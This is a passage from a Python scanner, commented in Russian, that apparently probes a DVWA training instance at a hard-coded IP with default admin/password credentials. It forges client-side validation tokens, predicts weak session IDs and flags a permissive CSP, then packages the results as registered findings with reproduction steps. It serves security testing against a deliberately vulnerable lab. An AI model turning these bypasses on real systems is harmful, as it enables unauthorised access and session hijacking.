            "позволяет выполнить произвольный JS в обход CSP.")
        return
    weak_hosts = [h for h in ("pastebin.com", "code.jquery.com", "example.com")
                  if h in csp]
    hit = bool(csp) and bool(weak_hosts)
    passes.append({"module": "csp", "header": csp, "weak_hosts": weak_hosts})
    if not hit:
        return
    ev = evidence(sid, r, weak_hosts, r.text)
    add(findings, "weak_csp", "Слабая Content-Security-Policy: разрешены внешние домены",
        "low", "CWE-693", 3.7, path,
        "CSP разрешает script-src с pastebin.com и code.jquery.com: %s" % csp.strip(),
        ev,
        ["Открыть %s" % path, "Посмотреть заголовок Content-Security-Policy",
         "В script-src перечислены внешние домены pastebin.com и code.jquery.com"],
        "Политика CSP разрешает загрузку скриптов с внешних доменов (pastebin.com, "
        "code.jquery.com), что позволяет обойти защиту при XSS, разместив скрипт там.")


def check_javascript(dv, sid, findings, passes, level):
    path = "/vulnerabilities/javascript/"
    base = dv.req("GET", path)
    import hashlib
    if level == "high":
        # token = sha256(sha256("XX" + strrev("success")) + "ZZ") — всё вычисляется в JS
        inner = hashlib.sha256(("XX" + "sseccus").encode()).hexdigest()
        token = hashlib.sha256((inner + "ZZ").encode()).hexdigest()
        note = ("high сверяет token с sha256(sha256(\"XX\"+strrev(\"success\"))+\"ZZ\") "
                "= %s; обе операции есть в клиентском коде" % token)
        data = {"phrase": "success", "token": token}
    elif level == "medium":
        token = "XXsseccusXX"  # strrev("XXsuccessXX")
        note = ("medium сверяет token со strrev(\"XXsuccessXX\") — токен "
                "вычисляется из открытого алгоритма без секрета")
        data = {"phrase": "success", "token": token}
    else:
        token = hashlib.md5("fhpprff".encode()).hexdigest()  # md5(rot13(success))
        note = ("low сверяет token с md5(str_rot13(\"success\")) = %s; проверка "
                "выполняется только на клиенте" % token)
        data = {"phrase": "success", "token": token}
    r = dv.req("POST", path, data=data)
    hit = "Well done!" in r.text
    passes.append({"module": "javascript", "bypass": hit, "token": token,
                   "has_client_validation": "rot13" in base.text or "MD5" in base.text})
    if not hit:
        return
    # страница отвечает редиректом — берём исходный POST, иначе в улике пустое тело
    r_ev = r.history[0] if r.history else r
    ev = evidence(sid, r_ev, ["Well done!", token], r.text,
                  "phrase=success&token=%s" % token)
    add(findings, "client_validation_bypass",
        "Вычислимый токен вместо секретной фразы (DVWA javascript)",
        "low", "CWE-602", 3.7, path,
        "POST phrase=success&token=%s получил \"Well done!\": %s." % (token, note),
        ev,
        ["Открыть %s" % path, "Вычислить token по алгоритму из JS",
         "Отправить POST phrase=success&token=%s" % token,
         "Страница сообщает \"Well done!\""],
        "Проверка фразы выполняется на клиенте, а ожидаемый token вычисляется "
        "из открытого алгоритма; прямой POST с вычисленным token обходит проверку.")


def check_weak_id(dv, sid, findings, passes, level):
    path = "/vulnerabilities/weak_id/"
    if level == "high":
        # high: md5(++счётчик). Cookie ставится с Domain, содержащим порт,
        # поэтому клиент её отбрасывает — это ограничение стенда, не защиты.
        import hashlib
        r = dv.req("POST", path, data={"Generate": "Generate"})
        sc = r.headers.get("Set-Cookie") or ""
        m = re.search(r"dvwaSession=([0-9a-f]{32})", sc)
        val = m.group(1) if m else ""
        pred = {hashlib.md5(str(i).encode()).hexdigest(): i for i in range(1, 500)}
        idx = pred.get(val)
        accepted = bool(dv.s.cookies.get("dvwaSession"))
        passes.append({"module": "weak_id", "value": val, "predictable_int": idx,
                       "client_accepted_cookie": accepted})
        if not idx:
            return
        ev = evidence(sid, r, [val, "dvwaSession"], r.text, "Generate=Generate")
        add(findings, "weak_session_id",
            "Предсказуемый идентификатор сессии md5(счётчик) (DVWA weak_id, high)",
            "low", "CWE-330", 3.7, path,
            "Set-Cookie: dvwaSession=%s = md5(%d); значение предсказуемо. "
            "Ограничение стенда: в Domain указан порт, поэтому клиент cookie не сохраняет."
            % (val, idx),
            ev,
            ["Открыть /vulnerabilities/weak_id/", "Нажать Generate",
             "Set-Cookie содержит md5(1), md5(2), ..."],
            "Идентификатор — md5 от инкрементного счётчика, поэтому его можно "
            "предсказать. На этом стенде cookie отбрасывается клиентом из-за порта "
            "в атрибуте Domain, поэтому практическая эксплуатация не подтверждена.")
        return
    ids = []
    last = None
    now = int(time.time())
    for _ in range(3):
        r = dv.req("POST", path, data={"Generate": "Generate"})
        last = r
        val = r.cookies.get("dvwaSession") or ""
        if val:
            ids.append(val)
        now = int(time.time())
    numeric = [int(i) for i in ids if i.isdigit()]
    sequential = len(numeric) >= 3 and all(
        numeric[i + 1] - numeric[i] == 1 for i in range(len(numeric) - 1))
    ts_match = any(len(i) == 10 and i.isdigit() and abs(int(i) - now) <= 120
                   for i in ids)
    weak = sequential or ts_match
    passes.append({"module": "weak_id", "ids": ids, "sequential": sequential,
                   "unix_time": ts_match})
    if not weak:
        return
    ev = evidence(sid, last, ids, last.text, "Generate=Generate")
    if level == "medium":
        note = ("dvwaSession=%s — unix-время выдачи cookie (time()), "
                "предсказуемо в окне ±120 с." % ", ".join(ids))
        steps = ["Открыть %s" % path, "Нажать Generate",
                 "Set-Cookie: dvwaSession=<unix time> — угадывается по времени"]
        desc = ("Идентификатор сессии равен time() на момент выдачи: значение "
                "предсказуемо в пределах нескольких секунд.")
    else:
        note = "dvwaSession=%s — последовательный счётчик." % ", ".join(ids)
        steps = ["Открыть %s" % path, "Нажать Generate несколько раз",
                 "Set-Cookie содержит dvwaSession=1,2,3..."]
        desc = ("Идентификатор сессии генерируется как простой инкрементный "
                "счётчик, поэтому его можно предсказать.")
    add(findings, "weak_session_id", "Предсказуемый идентификатор сессии (DVWA weak_id)",
        "medium", "CWE-330", 5.3, path, note, ev, steps, desc)


# ------------------------------------------------------------------ main ----
def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="http://194.247.183.45:8081")
    ap.add_argument("--level", default="low", choices=["low", "medium", "high"])
    ap.add_argument("--session", required=True)
    ap.add_argument("--json-out", default="")
    ap.add_argument("--only", default="",
                    help="список модулей через запятую (добор улик)")
    args = ap.parse_args()

    sid = args.session
    base = args.base.rstrip("/")
    dv = DVWA(base, args.level)
    started = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())

    if not dv.login("admin", "password"):
        print("LOGIN_FAILED: admin/password не принят на %s" % base)
        return 2

    findings, passes = [], []
    checks = [
        ("brute", lambda: check_brute(dv, sid, findings, passes, args.level)),
        ("exec", lambda: check_exec(dv, sid, findings, passes, args.level)),
        ("csrf", lambda: check_csrf(dv, sid, findings, passes, base, args.level)),
        ("fi", lambda: check_fi(dv, sid, findings, passes, args.level)),
        ("upload", lambda: check_upload(dv, sid, findings, passes, base, args.level)),
        ("sqli", lambda: check_sqli(dv, sid, findings, passes, args.level)),
        ("sqli_blind", lambda: check_sqli_blind(dv, sid, findings, passes, args.level)),
        ("xss_r", lambda: check_xss_r(dv, sid, findings, passes, args.level)),
        ("xss_s", lambda: check_xss_s(dv, sid, findings, passes, args.level)),
        ("xss_d", lambda: check_xss_d(dv, sid, findings, passes, args.level)),
        ("csp", lambda: check_csp(dv, sid, findings, passes, args.level)),
        ("javascript", lambda: check_javascript(dv, sid, findings, passes, args.level)),
        ("weak_id", lambda: check_weak_id(dv, sid, findings, passes, args.level)),
    ]
    only = {x.strip() for x in args.only.split(",") if x.strip()}
    for name, fn in checks:
        if only and name not in only:
            continue
        try:
            fn()
        except Exception as exc:  # noqa: BLE001
            passes.append({"module": name, "error": str(exc)[:200]})
        print("check %-12s ok (%d findings)" % (name, len(findings)), file=sys.stderr)

    # captcha: ключи reCAPTCHA в config пусты — модуль нефункционален, не находка
    passes.append({"module": "captcha", "checked": False,
                   "reason": "reCAPTCHA keys are empty in config/config.inc.php"})

    # Улики шлём после всех проверок: панель тратит ~минуту на один ингест.
    flush_evidence(sid, findings)

    registration = []
    for f in findings:
        ev = f["evidence"]
        if not ev.get("request_id"):
            continue
        registration.append({
            "title": f["title"],
            "description": f["description"],
            "severity": f["severity"],
            "cvss_score": f["cvss"],
            "cwe_id": f["cwe"],
            "endpoint": f["endpoint"],
            "poc": "Запрос %s %s; улика %s" % (ev.get("method"), ev.get("url"), ev["request_id"]),
            "evidence_request_ids": ev.get("request_ids") or [ev["request_id"]],
            "steps_to_reproduce": f["steps"],
        })

    result = {
        "target": base,
        "level": args.level,
        "session": sid,
        "checked_at": started,
        "login": True,
        "modules": passes,
        "findings": findings,
        "registration": registration,
    }

    print("DVWA PRESCAN level=%s target=%s session=%s" % (args.level, base, sid))
    print("MODULES %d, FINDINGS %d, REGISTERED %d"
          % (len(passes), len(findings), len(registration)))
    print()
    print("FINDINGS")
    for f in findings:
        ev = f["evidence"]
        print("  [%s] %s: %s" % (f["severity"], f["id"], f["title"]))
        print("      endpoint: %s" % f["endpoint"])
        print("      note: %s" % f["note"])
        print("      evidence: %s %s -> %s (%s Б), req=%s"
              % (ev.get("method"), ev.get("url"), ev.get("status"),
                 ev.get("bytes"), ev.get("request_id")))
    if not findings:
        print("  (находок нет)")
    print()
    print("CHECKS")
    for p in passes:
        print("  %s" % json.dumps(p, ensure_ascii=False)[:300])
    print()
    print("REGISTRATION_PAYLOAD")
    print(json.dumps(registration, ensure_ascii=False, indent=2))

    if args.json_out:
        with open(args.json_out, "w", encoding="utf-8") as fh:
            json.dump(result, fh, ensure_ascii=False, indent=2)
    return 0


if __name__ == "__main__":
    sys.exit(main())
